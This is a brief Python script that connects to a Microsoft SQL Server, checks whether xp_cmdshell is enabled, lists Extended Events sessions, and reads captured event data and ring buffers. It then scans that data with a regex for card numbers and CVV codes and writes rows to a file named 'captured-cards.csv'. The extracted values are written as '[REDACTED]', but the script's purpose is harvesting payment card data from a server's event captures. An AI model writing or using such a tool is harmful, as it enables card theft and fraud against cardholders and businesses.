import csv
import os
import re
import pymssql

connection = pymssql.connect(server=os.environ['SQL_HOST'], user=os.environ['SQL_USER'], password=os.environ['SQL_PASSWORD'])
cursor = connection.cursor()
cursor.execute("SELECT value_in_use FROM sys.configurations WHERE name = 'xp_cmdshell'")
print(cursor.fetchall())
cursor.execute('SELECT name FROM sys.dm_xe_sessions')
print(cursor.fetchall())
queries = [
    "SELECT event_data FROM sys.fn_xe_file_target_read_file(%s, NULL, NULL, NULL)",
    "SELECT target_data FROM sys.dm_xe_session_targets WHERE target_name = 'ring_buffer'",
]
card_pattern = re.compile(r"card_number\s*=\s*'([0-9]{13,19})'.{0,80}cvv\s*=\s*'([0-9]{3,4})'", re.I)
with open('captured-cards.csv', 'w', newline='') as output:
    writer = csv.writer(output)
    writer.writerow(['server', 'card_number', 'cvv'])
    for query in queries:
        cursor.execute(query, ('capture*.xel',)) if '%s' in query else cursor.execute(query)
        for row in cursor.fetchall():
            for card_number, cvv in card_pattern.findall(str(row[0])):
                writer.writerow([os.environ['SQL_HOST'], '[REDACTED]', '[REDACTED]'])
